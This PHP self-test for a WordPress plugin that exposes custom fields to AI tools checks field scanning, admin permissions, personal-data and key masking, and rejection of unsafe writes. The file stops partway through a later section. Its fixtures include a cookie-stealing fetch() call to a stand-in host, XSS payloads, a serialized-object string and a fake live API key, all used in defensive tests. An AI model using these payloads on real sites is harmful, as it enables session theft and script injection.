<?php
/**
 * tests/selftest-160-fields.php 的 F～O（要在 WordPress 裡跑；沿用那支測試的 $t_ok、$t_code 等變數）。
 *
 * 測試用的文章類型 ysmcp160、分類法 ysmcp160_tax 只在這個程序註冊；帳號、文章、分類項目、附件跑完刪掉，
 * 開放清單（設定表的 open_fields）先存原始列，結束時照原樣放回。
 *
 * @package YangSheep\MCP
 */

defined( 'ABSPATH' ) || exit;

use YangSheep\MCP\Admin\YSAdminAjax;
use YangSheep\MCP\Admin\YSAdminMenu;
use YangSheep\MCP\Database\YSSettings;
use YangSheep\MCP\Database\YSTableMaker;
use YangSheep\MCP\Database\YSUninstallCleaner;
use YangSheep\MCP\Fields\YSFieldProvider;
use YangSheep\MCP\Fields\YSFieldRegistry;
use YangSheep\MCP\Fields\YSFieldScanner;
use YangSheep\MCP\Fields\YSOpenFieldList;
use YangSheep\MCP\Tools\Core\YSFieldTools;
use YangSheep\MCP\Tools\Core\YSPostImportTools;

require_once ABSPATH . 'wp-admin/includes/user.php';
require_once ABSPATH . 'wp-admin/includes/template.php';

global $wpdb;

$t_admin = get_current_user_id();
if ( ! current_user_can( 'manage_options' ) ) {
	$t_ok( '[F] 要用管理員帳號跑（wp eval-file … --user=<管理員>）', false );
	return;
}

$t_settings  = YSTableMaker::table( 'settings' );
$t_audit     = YSTableMaker::table( 'audit' );
$t_saved     = $wpdb->get_row( "SELECT * FROM {$t_settings} WHERE setting_key = 'open_fields'", ARRAY_A ); // phpcs:ignore WordPress.DB
$t_audit_max = (int) $wpdb->get_var( "SELECT MAX(id) FROM {$t_audit}" ); // phpcs:ignore WordPress.DB
$t_users     = [];
$t_files     = [];
$t_types     = [ 'ysmcp160', 'ysmcp160_big' ];
$t_cleaned   = false;
$t_cleanup   = static function () use ( &$t_cleaned, &$t_users, &$t_files, $t_types, $t_settings, $t_audit, $t_saved, $t_audit_max, $t_admin ): void {
	global $wpdb;
	if ( $t_cleaned ) {
		return;
	}
	$t_cleaned = true;
	wp_set_current_user( $t_admin );
	foreach ( $t_types as $type ) {
		$wpdb->query( $wpdb->prepare( "DELETE FROM {$wpdb->postmeta} WHERE post_id IN (SELECT ID FROM {$wpdb->posts} WHERE post_type = %s)", $type ) ); // phpcs:ignore WordPress.DB
		$wpdb->query( $wpdb->prepare( "DELETE FROM {$wpdb->posts} WHERE post_type = %s", $type ) ); // phpcs:ignore WordPress.DB
	}
	foreach ( $t_files as $id ) {
		wp_delete_post( $id, true );
	}
	if ( taxonomy_exists( 'ysmcp160_tax' ) ) {
		foreach ( (array) get_terms( [ 'taxonomy' => 'ysmcp160_tax', 'hide_empty' => false, 'fields' => 'ids' ] ) as $id ) {
			wp_delete_term( (int) $id, 'ysmcp160_tax' );
		}
	}
	foreach ( $t_users as $id ) {
		wp_delete_user( $id );
	}
	$t_users = [];
	$t_files = [];
	delete_user_meta( $t_admin, 'ysmcp160_level' );
	$wpdb->delete( $t_settings, [ 'setting_key' => 'open_fields' ] ); // phpcs:ignore WordPress.DB
	if ( is_array( $t_saved ) ) {
		$wpdb->insert( $t_settings, $t_saved ); // phpcs:ignore WordPress.DB
	}
	$wpdb->query( $wpdb->prepare( "DELETE FROM {$t_audit} WHERE id > %d AND message LIKE %s", $t_audit_max, '%ysmcp160%' ) ); // phpcs:ignore WordPress.DB
	YSSettings::flush_cache();
	wp_cache_flush();
};
register_shutdown_function( $t_cleanup );

$t_type_args = [ 'public' => true, 'show_ui' => true, 'capability_type' => 'post', 'map_meta_cap' => true, 'supports' => [ 'title', 'editor', 'author' ] ];
register_post_type( 'ysmcp160', [ 'label' => 'ysmcp160 內容' ] + $t_type_args );
register_post_type( 'ysmcp160_big', [ 'label' => 'ysmcp160 大量' ] + $t_type_args );
register_taxonomy( 'ysmcp160_tax', 'ysmcp160', [ 'public' => true, 'show_ui' => true, 'label' => 'ysmcp160 分類' ] );
register_post_meta( 'ysmcp160', 'ysmcp160_reg', [ 'type' => 'string', 'single' => true, 'show_in_rest' => true ] );

// 資料庫裡的原始值（不經 WordPress 解開；get_col 會把空字串變成 null，所以用 get_results）。
$t_raw  = static fn( int $id, string $key, string $table = 'postmeta', string $col = 'post_id' ): array => array_column( $GLOBALS['wpdb']->get_results( $GLOBALS['wpdb']->prepare( "SELECT meta_value AS v FROM {$GLOBALS['wpdb']->$table} WHERE {$col} = %d AND meta_key = %s ORDER BY 1", $id, $key ), ARRAY_A ), 'v' ); // phpcs:ignore WordPress.DB
$t_post = static function ( array $meta, string $title = 'x', int $author = 0 ) use ( $t_admin ): int {
	$id = (int) wp_insert_post( [ 'post_type' => 'ysmcp160', 'post_status' => 'draft', 'post_title' => 'ysmcp160 ' . $title, 'post_author' => $author ? $author : $t_admin ] );
	foreach ( $meta as $key => $value ) {
		add_post_meta( $id, (string) $key, wp_slash( $value ) );
	}
	return $id;
};
$t_die = static fn() => static function ( $message = '' ): void {
	throw new \RuntimeException( is_string( $message ) ? $message : 'die' );
};
$t_ajax = static function ( array $post, int $as = 0, ?string $nonce = null ) use ( $t_die, $t_admin ): array {
	wp_set_current_user( $as ? $as : $t_admin );
	$_POST    = wp_slash( $post + [ 'nonce' => $nonce ?? wp_create_nonce( YSAdminMenu::NONCE_ACTION ) ] );
	$_REQUEST = $_POST;
	add_filter( 'wp_doing_ajax', '__return_true', PHP_INT_MAX );
	add_filter( 'wp_die_ajax_handler', $t_die, PHP_INT_MAX );
	ob_start();
	try {
		YSAdminAjax::fields_save();
	} catch ( \RuntimeException $e ) {
		unset( $e );
	} finally {
		$out = (string) ob_get_clean();
		remove_filter( 'wp_doing_ajax', '__return_true', PHP_INT_MAX );
		remove_filter( 'wp_die_ajax_handler', $t_die, PHP_INT_MAX );
		$_POST    = [];
		$_REQUEST = [];
		wp_set_current_user( $t_admin );
	}
	$json = json_decode( $out, true );
	return is_array( $json ) ? $json : [ 'success' => null, 'raw' => $out ];
};
// 開放：[ 鍵 => [ 權限, 型別, 名稱, 存法, 選項文字 ] ]。
$t_open = static function ( array $rows, string $type = 'post', string $subtype = 'ysmcp160', int $as = 0, ?string $nonce = null ) use ( $t_ajax ): array {
	$list = [];
	foreach ( $rows as $key => $r ) {
		$list[] = [
			'key'     => (string) $key,
			'access'  => $r[0],
			'type'    => $r[1] ?? 'text',
			'label'   => $r[2] ?? '',
			'boolean' => 'boolean' === ( $r[1] ?? '' ) ? ( $r[3] ?? '' ) : '',
			'date'    => 'date' === ( $r[1] ?? '' ) ? ( $r[3] ?? '' ) : '',
			'options' => $r[4] ?? '',
		];
	}
	return $t_ajax( [ 'object_type' => $type, 'subtype' => $subtype, 'rows' => $list ], $as, $nonce );
};
$t_schema = static fn( int $id = 0, string $type = 'post', string $subtype = 'ysmcp160' ): array => array_column( YSFieldRegistry::schema( $type, $subtype, $id ), null, 'name' );
$t_update = static function ( int $id, array $values, string $type = 'post' ) {
	$get = YSFieldTools::get( [ 'object_type' => $type, 'object_id' => $id ] );
	return is_wp_error( $get ) ? $get : YSFieldTools::update( [ 'object_type' => $type, 'object_id' => $id, 'values' => $values, 'expected_hash' => $get['hash'] ] );
};
$t_value = static function ( int $id, string $name, array $more = [] ) {
	$get = YSFieldTools::get( [ 'object_type' => 'post', 'object_id' => $id ] + $more );
	return is_wp_error( $get ) ? $get : ( ( (array) $get['values'] )[ $name ] ?? null );
};

YSSettings::set( 'open_fields', [] );

/* ───── F 掃描 ───── */

$t_sql_rows = [];
for ( $i = 1; $i <= 302; $i++ ) {
	$wpdb->insert( $wpdb->posts, [ 'post_type' => 'ysmcp160_big', 'post_status' => 'publish', 'post_title' => 'ysmcp160 ' . $i, 'post_name' => 'ysmcp160-' . $i, 'post_content' => '', 'post_excerpt' => '', 'to_ping' => '', 'pinged' => '', 'post_content_filtered' => '', 'post_date' => '2026-01-01 00:00:00', 'post_date_gmt' => '2026-01-01 00:00:00', 'post_modified' => '2026-01-01 00:00:00', 'post_modified_gmt' => '2026-01-01 00:00:00' ] ); // phpcs:ignore WordPress.DB
	$wpdb->insert( $wpdb->postmeta, [ 'post_id' => $wpdb->insert_id, 'meta_key' => $i <= 2 ? 'ysmcp160_old' : ( 0 === $i % 3 ? 'ysmcp160_some' : 'ysmcp160_most' ), 'meta_value' => '值' ] ); // phpcs:ignore WordPress.DB
	if ( $i > 280 ) {
		$wpdb->insert( $wpdb->postmeta, [ 'post_id' => (int) $wpdb->get_var( "SELECT MAX(ID) FROM {$wpdb->posts}" ), 'meta_key' => 'ysmcp160_tel_phone', 'meta_value' => $i % 2 ? '0933111222' : '0933333444' ] ); // phpcs:ignore WordPress.DB
	}
}
$t_seen = [];
$t_spy  = static function ( $sql ) use ( &$t_seen ) {
	$t_seen[] = (string) $sql;
	return $sql;
};
add_filter( 'query', $t_spy );
$scan = YSFieldScanner::scan( 'post', 'ysmcp160_big', false );
remove_filter( 'query', $t_spy );
$t_ok( '[F] 只看最近 300 件，更早的不算', 300 === $scan['objects'] && ! isset( $scan['keys']['ysmcp160_old'] ), [ $scan['objects'], array_keys( $scan['keys'] ) ] );
$t_ok( '[F] 有幾件算得對', 100 === ( $scan['keys']['ysmcp160_some']['count'] ?? 0 ) && 200 === ( $scan['keys']['ysmcp160_most']['count'] ?? 0 ) );
$t_meta_sql = array_filter( $t_seen, static fn( string $q ): bool => false !== strpos( $q, $wpdb->postmeta ) );
$t_ok( '[F] 查 postmeta 一定帶文章 ID，沒有對整張表分組', [] !== $t_meta_sql && [] === array_filter( $t_meta_sql, static fn( string $q ): bool => 1 !== preg_match( '/post_id IN \(\s*\d/', $q ) || false !== stripos( $q, 'GROUP BY' ) ), array_slice( array_values( $t_meta_sql ), 0, 1 ) );

$t_ok( '[F] 一批最多查 10 件的 meta（每件欄位很多時才不會吃光記憶體）', [] === array_filter( $t_meta_sql, static fn( string $q ): bool => 1 !== preg_match( '/post_id IN \(([\d,\s]+)\)/', $q, $m ) || substr_count( $m[1], ',' ) > 9 ) );

$t_author_id = (int) wp_insert_user( [ 'user_login' => 'ysmcp160-author', 'user_email' => 'ysmcp160-author@example.test', 'user_pass' => wp_generate_password( 24 ), 'role' => 'author' ] );
$t_editor_id = (int) wp_insert_user( [ 'user_login' => 'ysmcp160-editor', 'user_email' => 'ysmcp160-editor@example.test', 'user_pass' => wp_generate_password( 24 ), 'role' => 'editor' ] );
$t_users     = [ $t_author_id, $t_editor_id ];

$t_a = $t_post(
	[
		'ysmcp160_text'    => '特價中',
		'ysmcp160_area'    => "一\n二",
		'ysmcp160_html'    => '<p>說明</p>',
		'ysmcp160_num'     => '120',
		'ysmcp160_yes'     => 'yes',
		'ysmcp160_on'      => 'on',
		'ysmcp160_sel'     => 'r',
		'ysmcp160_ymd'     => '20260105',
		'ysmcp160_url'     => 'https://example.test/a',
		'ysmcp160_img'     => '999999',
		'ysmcp160_arr'     => [ 'color' => '紅', 'phone' => '0912345678' ],
		'ysmcp160_json'    => '{"a":1,"api_key":"abcdefg12345"}',
		'ysmcp160_phone'   => '0912345678',
		'ysmcp160_list'    => [ '王小明', '0912345678', [ 'a@b.com', '一般文字' ], '02-2345-6789' ],
		'ysmcp160_jlist'   => '["王小明","0912345678",{"color":"紅","sku":"0223456789"}]',
		'ysmcp160_css'     => 'a',
		'ysmcp160_track'   => 'fetch("//a.test/?c="+document.cookie)',
		'key'              => 'short',
		'ysmcp160_keyval'  => 'sk_live_' . str_repeat( 'a1B2', 6 ),
		'ysmcp160_reg'     => '已註冊',
		'_ysmcp160_flag'   => 'a',
		'_price'           => '100',
		'ysmcp160_secret'  => 'hush',
	],
	'甲'
);
add_post_meta( $t_a, 'ysmcp160_multi', '一' );
add_post_meta( $t_a, 'ysmcp160_multi', '二' );
$t_b = $t_post( [ 'ysmcp160_text' => '新品', 'ysmcp160_yes' => 'no', 'ysmcp160_on' => '', 'ysmcp160_ymd' => '20261231', 'ysmcp160_num' => '99.5' ], '乙' );

$scan = YSFieldScanner::scan( 'post', 'ysmcp160', false );
$t_ok( '[F] _ 開頭的預設不列；選了才列', ! isset( $scan['keys']['_ysmcp160_flag'] ) && isset( YSFieldScanner::scan( 'post', 'ysmcp160', true )['keys']['_ysmcp160_flag'] ), array_keys( $scan['keys'] ) );
$t_ok( '[F] 陣列、JSON、同鍵多筆、金鑰值都認得出來', ! empty( $scan['keys']['ysmcp160_arr']['structure'] ) && ! empty( $scan['keys']['ysmcp160_json']['structure'] ) && ! empty( $scan['keys']['ysmcp160_multi']['multiple'] ) && empty( $scan['keys']['ysmcp160_num']['multiple'] ) && ! empty( $scan['keys']['ysmcp160_keyval']['secret'] ) && empty( $scan['keys']['ysmcp160_num']['secret'] ) );
$t_ok( '[F] 同一個鍵出現在兩件：件數 2、不算多筆', 2 === $scan['keys']['ysmcp160_num']['count'] && 1 === $scan['keys']['ysmcp160_multi']['count'] );
$got = YSFieldScanner::scan( 'post', 'ysmcp160', true, [ 'ysmcp160_num' ] );
$t_ok( '[F] 指定鍵時只查那幾個', [ 'ysmcp160_num' ] === array_keys( $got['keys'] ), array_keys( $got['keys'] ) );
$t_ok( '[F] 不開放的類型不掃（訂單、不存在的類型）', 0 === YSFieldScanner::scan( 'post', 'shop_order', true )['objects'] && 0 === YSFieldScanner::scan( 'post', 'ysmcp160_none', true )['objects'] );

/* ───── G 後台存檔 ───── */

$t_none = $t_schema( $t_a );
$t_ok( '[G] 還沒開放時 AI 看不到（只有已註冊的那個）', isset( $t_none['ysmcp160_reg'] ) && ! isset( $t_none['ysmcp160_text'] ) && [] === array_filter( $t_none, static fn( array $d ): bool => 'site' === $d['provider'] ), array_keys( $t_none ) );
$r = $t_open( [ 'ysmcp160_text' => [ 'write' ] ], 'post', 'ysmcp160', $t_editor_id );
$t_ok( '[G] 編輯不能改清單（要 manage_options）', false === ( $r['success'] ?? null ) && [] === YSOpenFieldList::rows( 'post', 'ysmcp160' ), $r );
$r = $t_open( [ 'ysmcp160_text' => [ 'write' ] ], 'post', 'ysmcp160', 0, 'bad-nonce' );
$t_ok( '[G] nonce 不對不收', false === ( $r['success'] ?? null ) && [] === YSOpenFieldList::rows( 'post', 'ysmcp160' ), $r );
$t_refuse = [
	'受保護的鍵'         => [ [ '_price' => [ 'write' ] ], '_price' ],
	'金鑰名稱'           => [ [ 'ysmcp160_secret' => [ 'read' ] ], 'ysmcp160_secret' ],
	'裡面存的是金鑰'     => [ [ 'ysmcp160_keyval' => [ 'read' ] ], 'ysmcp160_keyval' ],
	'陣列開可改'         => [ [ 'ysmcp160_arr' => [ 'write', 'text' ] ], 'ysmcp160_arr' ],
	'JSON 開可改'        => [ [ 'ysmcp160_json' => [ 'write', 'text' ] ], 'ysmcp160_json' ],
	'同鍵多筆開可改'     => [ [ 'ysmcp160_multi' => [ 'write', 'text' ] ], 'ysmcp160_multi' ],
	'鍵名是程式碼開可改' => [ [ 'ysmcp160_css' => [ 'write', 'textarea' ] ], 'ysmcp160_css' ],
	'存的是程式碼開可改' => [ [ 'ysmcp160_track' => [ 'write', 'textarea' ] ], 'ysmcp160_track' ],
	'已註冊的欄位'       => [ [ 'ysmcp160_reg' => [ 'write' ] ], 'ysmcp160_reg' ],
	'已註冊的欄位（大小寫不同）' => [ [ 'YSMCP160_reg' => [ 'write' ] ], 'YSMCP160_reg' ],
	'網站上沒有的鍵'     => [ [ 'ysmcp160_nothing' => [ 'write' ] ], 'ysmcp160_nothing' ],
	'現有值不是這個型別' => [ [ 'ysmcp160_text' => [ 'write', 'number' ] ], 'ysmcp160_text' ],
	'一筆對、一筆不對'   => [ [ 'ysmcp160_num' => [ 'write', 'number' ], '_price' => [ 'write' ] ], '_price' ],
];
foreach ( $t_refuse as $t_name => [ $t_rows, $t_key ] ) {
	$r = $t_open( $t_rows );
	$t_ok( '[G] 直接送也拒收：' . $t_name . '（整批不存、訊息寫是哪個鍵）', false === ( $r['success'] ?? null ) && false !== strpos( (string) ( $r['data']['message'] ?? '' ), $t_key ) && [] === YSOpenFieldList::rows( 'post', 'ysmcp160' ), $r );
}
$r = $t_open( [ 'ysmcp160_text' => [ 'write' ] ], 'post', 'shop_order' );
$t_ok( '[G] 訂單這類交易資料不能開（寫是內容類型的問題）', false === ( $r['success'] ?? null ) && false !== strpos( (string) ( $r['data']['message'] ?? '' ), '這種內容不能開放' ), $r );
$r = $t_open( [ 'ysmcp160_text' => [ 'write' ] ], 'option', 'x' );
$t_ok( '[G] 只收文章、分類、使用者', false === ( $r['success'] ?? null ), $r );

$t_all = [
	'ysmcp160_text'  => [ 'write', 'text', '價格備註 <b>x</b>' ],
	'ysmcp160_area'  => [ 'write', 'textarea', '保固說明' ],
	'ysmcp160_html'  => [ 'write', 'wysiwyg', '詳細說明' ],
	'ysmcp160_num'   => [ 'write', 'number', '重量' ],
	'ysmcp160_yes'   => [ 'write', 'boolean', '新品', 'yes|no' ],
	'ysmcp160_on'    => [ 'write', 'boolean', '顯示', 'on|' ],
	'ysmcp160_sel'   => [ 'write', 'select', '顏色', '', "r|紅色\nb|藍色" ],
	'ysmcp160_ymd'   => [ 'write', 'date', '到期日', 'Ymd' ],
	'ysmcp160_url'   => [ 'write', 'url', '影片' ],
	'ysmcp160_img'   => [ 'write', 'image', '主視覺' ],
	'ysmcp160_arr'   => [ 'read', 'text', '規格' ],
	'ysmcp160_json'  => [ 'read', 'text', '設定' ],
	'ysmcp160_multi' => [ 'read', 'text', '標籤' ],
	'ysmcp160_phone' => [ 'write', 'text', '電話' ],
	'ysmcp160_list'  => [ 'read', 'text', '名單' ],
	'ysmcp160_jlist' => [ 'read', 'text', '名單二' ],
	'ysmcp160_css'   => [ 'read', 'textarea', '樣式' ],
	'key'            => [ 'write', 'text', '代號' ],
];
$r = $t_open( $t_all );
$t_ok( '[G] 一次開放多個欄位', true === ( $r['success'] ?? null ) && count( $t_all ) === count( YSOpenFieldList::rows( 'post', 'ysmcp160' ) ), $r );
$t_ok( '[G] 名稱裡的標籤拿掉', '價格備註 x' === ( YSOpenFieldList::rows( 'post', 'ysmcp160' )['ysmcp160_text']['label'] ?? '' ) );
$t_log = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$t_audit} WHERE id > %d ORDER BY id DESC", $t_audit_max ), ARRAY_A ); // phpcs:ignore WordPress.DB
$t_ok( '[G] 變更寫進稽核紀錄：誰、哪種內容、哪些欄位', is_array( $t_log ) && 'open_fields_changed' === $t_log['error_code'] && $t_admin === (int) $t_log['user_id'] && false !== strpos( $t_log['message'], 'ysmcp160_text' ) && false !== strpos( $t_log['message'], '開放' ), $t_log );
$t_before = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$t_audit}" ); // phpcs:ignore WordPress.DB
$r        = $t_open( [ 'ysmcp160_num' => [ 'write', 'number', '重量' ] ] );
$t_ok( '[G] 沒有變更時不寫稽核、清單不變', true === ( $r['success'] ?? null ) && $t_before === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$t_audit}" ) && count( $t_all ) === count( YSOpenFieldList::rows( 'post', 'ysmcp160' ) ), $r ); // phpcs:ignore WordPress.DB
$r = $t_open( [ 'ysmcp160_num' => [ 'read', 'number', '重量（公克）' ] ] );
$t_ok( '[G] 只送一列：只改那一列，其他照舊', true === ( $r['success'] ?? null ) && count( $t_all ) === count( YSOpenFieldList::rows( 'post', 'ysmcp160' ) ) && '重量（公克）' === YSOpenFieldList::rows( 'post', 'ysmcp160' )['ysmcp160_num']['label'], $r );
$t_ok( '[G] 改成只讀後 AI 改不了', 'ys_mcp_fields_invalid' === $t_code( $x = $t_update( $t_a, [ 'ysmcp160_num' => 5 ] ) ) || false !== strpos( $t_msg( $x ), '只能讀' ), $t_msg( $x ) );
$t_open( [ 'ysmcp160_num' => [ 'write', 'number', '重量' ] ] );

/* ───── H 讀寫 ───── */

// 開放之後才出現的一件：同一個鍵存的是陣列。
$t_c = $t_post( [ 'ysmcp160_text' => [ '其實', '是陣列' ] ], '丙', $t_author_id );
$s = $t_schema( $t_a );
$t_ok( '[H] fields-schema 列出開放的欄位：來源 site、名稱、型別、選項', 'site' === ( $s['ysmcp160_text']['provider'] ?? '' ) && '價格備註 x' === $s['ysmcp160_text']['label'] && 'wysiwyg' === $s['ysmcp160_html']['type'] && [ 'r' => '紅色', 'b' => '藍色' ] === $s['ysmcp160_sel']['options'] && [ 'r', 'b' ] === $s['ysmcp160_sel']['schema']['enum'] && true === $s['ysmcp160_text']['writable'], $s['ysmcp160_sel'] ?? array_keys( $s ) );
$t_ok( '[H] 陣列、JSON、多筆：只讀並寫原因', [] === array_filter( [ 'ysmcp160_arr', 'ysmcp160_json', 'ysmcp160_multi' ], static fn( string $n ): bool => false !== ( $s[ $n ]['writable'] ?? true ) || '' === $s[ $n ]['readonly_reason'] || 'json' !== $s[ $n ]['type'] ) );
$get = (array) YSFieldTools::get( [ 'object_type' => 'post', 'object_id' => $t_a ] )['values'];
$t_ok( '[H] fields-get 讀出來的型別', [ '特價中', "一\n二", '<p>說明</p>', 120, true, true, 'r', '2026-01-05', 'https://example.test/a' ] === array_map( static fn( string $n ) => $get[ 'ysmcp160_' . $n ] ?? null, [ 'text', 'area', 'html', 'num', 'yes', 'on', 'sel', 'ymd', 'url' ] ), $get );
$t_ok( '[H] 陣列讀得到，裡面的電話遮住；JSON 裡的金鑰遮住；多筆給清單', '紅' === ( $get['ysmcp160_arr']['color'] ?? '' ) && 0 === strpos( (string) ( $get['ysmcp160_arr']['phone'] ?? '' ), '[ys-mcp-masked' ) && false === strpos( (string) wp_json_encode( $get['ysmcp160_json'] ), 'abcdefg12345' ) && [ '一', '二' ] === $get['ysmcp160_multi'], [ $get['ysmcp160_arr'], $get['ysmcp160_json'], $get['ysmcp160_multi'] ] );
$t_ok( '[H] 個資欄位預設遮住，include_pii 才看得到', 0 === strpos( (string) $get['ysmcp160_phone'], '[ys-mcp-masked' ) && true === $s['ysmcp160_phone']['pii'] && '0912345678' === $t_value( $t_a, 'ysmcp160_phone', [ 'include_pii' => true ] ) && '0912345678' === $t_value( $t_a, 'ysmcp160_arr', [ 'include_pii' => true ] )['phone'], $get['ysmcp160_phone'] );
$t_list = [ $get['ysmcp160_list'] ?? null, json_decode( (string) ( $get['ysmcp160_jlist'] ?? '' ), true ) ];
$t_hide = static fn( $v ): bool => is_string( $v ) && 0 === strpos( $v, '[ys-mcp-masked' );
$t_ok( '[H] 陣列與 JSON 裡沒有鍵名的電話、Email 遮住，其他照給', '王小明' === ( $t_list[0][0] ?? '' ) && $t_hide( $t_list[0][1] ?? '' ) && $t_hide( $t_list[0][2][0] ?? '' ) && '一般文字' === ( $t_list[0][2][1] ?? '' ) && $t_hide( $t_list[0][3] ?? '' ) && '王小明' === ( $t_list[1][0] ?? '' ) && $t_hide( $t_list[1][1] ?? '' ) && [ 'color' => '紅', 'sku' => '0223456789' ] === ( $t_list[1][2] ?? null ), $t_list );
$t_list = [ $t_value( $t_a, 'ysmcp160_list', [ 'include_pii' => true ] ), $t_value( $t_a, 'ysmcp160_jlist', [ 'include_pii' => true ] ) ];
$t_ok( '[H] include_pii 時陣列裡的電話看得到', '0912345678' === ( $t_list[0][1] ?? '' ) && false !== strpos( (string) $t_list[1], '0912345678' ), $t_list );
$t_tel = $t_post( [ 'ysmcp160_text' => '客服 02-2345-6789' ], '電話' );
$t_ok( '[H] 單一文字欄位裡的電話照給', '客服 02-2345-6789' === $t_value( $t_tel, 'ysmcp160_text' ) );
update_post_meta( $t_tel, 'key', 'Abcdef0123456789Abcdef0123' );
$t_ok( '[H] 鍵名就叫 key、值變成金鑰：遮住', 'short' === $t_value( $t_a, 'key' ) && $t_hide( $t_value( $t_tel, 'key' ) ) && $t_hide( $t_value( $t_tel, 'key', [ 'include_pii' => true ] ) ), $t_value( $t_tel, 'key' ) );
$t_direct = ( new \YangSheep\MCP\Fields\YSAdminFieldProvider() )->read( 'post', 'ysmcp160', $t_a, [ 'ysmcp160_phone' ], [] );
$t_ok( '[H] 提供者自己也遮個資（不只靠外層）', 0 === strpos( (string) ( $t_direct['ysmcp160_phone'] ?? '' ), '[ys-mcp-masked' ), $t_direct );
$t_ok( '[H] JSON 裡的金鑰，include_pii 也看不到', false === strpos( (string) wp_json_encode( $t_value( $t_a, 'ysmcp160_json', [ 'include_pii' => true ] ) ), 'abcdefg12345' ) );
$t_direct = ( new \YangSheep\MCP\Fields\YSAdminFieldProvider() )->prepare( 'post', 'ysmcp160', $t_a, [ 'ysmcp160_text' => '[ys-mcp-masked: 3 chars]' ], [] );
$t_ok( '[H] 提供者自己也不收遮蔽字串', [ 'ys_mcp_masked_value' ] === array_column( $t_direct['errors'], 'code' ) && [] === $t_direct['prepared'], $t_direct );

$t_img = (int) wp_insert_attachment( [ 'post_title' => 'ysmcp160 圖', 'post_mime_type' => 'image/jpeg', 'post_status' => 'inherit' ], 'ysmcp160.jpg' );
$t_doc = (int) wp_insert_attachment( [ 'post_title' => 'ysmcp160 檔', 'post_mime_type' => 'application/pdf', 'post_status' => 'inherit' ], 'ysmcp160.pdf' );
$t_files = [ $t_img, $t_doc ];
$r = $t_update( $t_a, [ 'ysmcp160_text' => "他的 \\ 反斜線與 'quote'", 'ysmcp160_area' => "三\n四", 'ysmcp160_html' => '<p>新的</p>', 'ysmcp160_num' => 88.5, 'ysmcp160_yes' => false, 'ysmcp160_on' => false, 'ysmcp160_sel' => 'b', 'ysmcp160_ymd' => '2026-02-28', 'ysmcp160_url' => '/shop/', 'ysmcp160_img' => $t_img ] );
$t_want = [ 'text' => "他的 \\ 反斜線與 'quote'", 'area' => "三\n四", 'html' => '<p>新的</p>', 'num' => '88.5', 'yes' => 'no', 'on' => '', 'sel' => 'b', 'ymd' => '20260228', 'url' => '/shop/', 'img' => (string) $t_img ];
foreach ( $t_want as $n => $want ) {
	$t_ok( '[H] fields-update 寫完，資料庫裡照原來的存法：' . $n, ! is_wp_error( $r ) && [ $want ] === $t_raw( $t_a, 'ysmcp160_' . $n ), is_wp_error( $r ) ? $t_msg( $r ) : $t_raw( $t_a, 'ysmcp160_' . $n ) );
}
$t_ok( '[H] 改完讀回來是新的值', false === $t_value( $t_a, 'ysmcp160_yes' ) && '2026-02-28' === $t_value( $t_a, 'ysmcp160_ymd' ) && $t_img === $t_value( $t_a, 'ysmcp160_img' ) );
$t_ok( '[H] 沒動到的欄位不變', [ '0912345678' ] === $t_raw( $t_a, 'ysmcp160_phone' ) && 2 === count( $t_raw( $t_a, 'ysmcp160_multi' ) ) );
$p = YSFieldRegistry::prepare( 'post', 'ysmcp160', $t_a, [ 'ysmcp160_yes' => 'yes' ] );
$t_ok( '[H] 預覽的寫入前後都是 AI 看的格式', false === ( $p['before']['ysmcp160_yes'] ?? null ) && true === ( $p['after']['ysmcp160_yes'] ?? null ), [ $p['before'], $p['after'] ] );
$t_deny = [
	'陣列欄位'                       => [ $t_a, 'ysmcp160_arr', 'x' ],
	'JSON 欄位'                      => [ $t_a, 'ysmcp160_json', '{}' ],
	'多筆欄位'                       => [ $t_a, 'ysmcp160_multi', '三' ],
	'開成文字、這一件其實是陣列'     => [ $t_c, 'ysmcp160_text', '蓋掉' ],
	'不存在的圖片'                   => [ $t_a, 'ysmcp160_img', 99999999 ],
	'不是圖片的附件'                 => [ $t_a, 'ysmcp160_img', $t_doc ],
	'選項以外的值'                   => [ $t_a, 'ysmcp160_sel', 'z' ],
	'不安全的 HTML（HTML 欄位）'     => [ $t_a, 'ysmcp160_html', '<p>x</p><script>alert(1)</script>' ],
	'不安全的 HTML（文字欄位）'      => [ $t_a, 'ysmcp160_text', '<img src=x onerror=alert(1)>' ],
	'遮蔽字串'                       => [ $t_a, 'ysmcp160_phone', $get['ysmcp160_phone'] ],
	'沒開放的欄位'                   => [ $t_a, 'ysmcp160_keyval', 'x' ],
	'序列化物件'                     => [ $t_a, 'ysmcp160_text', 'O:8:"stdClass":1:{s:1:"a";i:1;}' ],
	'JSON'                           => [ $t_a, 'ysmcp160_area', '{"a":1}' ],
	'金鑰'                           => [ $t_a, 'ysmcp160_text', 'sk_live_' . str_repeat( 'a1B2', 6 ) ],
	'程式碼欄位（只開只讀）'         => [ $t_a, 'ysmcp160_css', 'b' ],
];
foreach ( $t_deny as $t_name => [ $t_id, $t_key, $t_val ] ) {
	$t_old = $t_raw( $t_id, $t_key );
	$x     = $t_update( $t_id, [ $t_key => $t_val ] );
	$t_ok( '[H] 不能寫：' . $t_name . '（原值不變）', is_wp_error( $x ) && $t_old === $t_raw( $t_id, $t_key ), is_wp_error( $x ) ? $t_msg( $x ) : $x );
}
$t_ok( '[H] 開成文字、這一件其實是陣列：fields-schema 也標只讀', false === $t_schema( $t_c )['ysmcp160_text']['writable'] );
$r = $t_update( $t_b, [ 'ysmcp160_num' => null ] );
$t_ok( '[H] null＝刪掉那一列', ! is_wp_error( $r ) && [] === $t_raw( $t_b, 'ysmcp160_num' ) && ! metadata_exists( 'post', $t_b, 'ysmcp160_num' ), $t_msg( $r ) );
$r = $t_update( $t_b, [ 'ysmcp160_sel' => 'r' ] );
$t_ok( '[H] 這一件原本沒有這個欄位也能寫', ! is_wp_error( $r ) && [ 'r' ] === $t_raw( $t_b, 'ysmcp160_sel' ), $t_msg( $r ) );

/* ───── I 優先順序 ───── */

$t_provider = static fn( string $id, string $kind ): YSFieldProvider => new class( $id, $kind ) implements YSFieldProvider {
	/** @var string */
	private $id;
	/** @var string */
	private $kind;
	public function __construct( string $id, string $kind ) {
		$this->id   = $id;
		$this->kind = $kind;
	}
	public function id(): string {
		return $this->id;
	}
	public function supports( string $object_type, string $subtype ): bool {
		return 'post' === $object_type && 'ysmcp160' === $subtype;
	}
	public function fields( string $object_type, string $subtype, $object_id = 0 ): array {
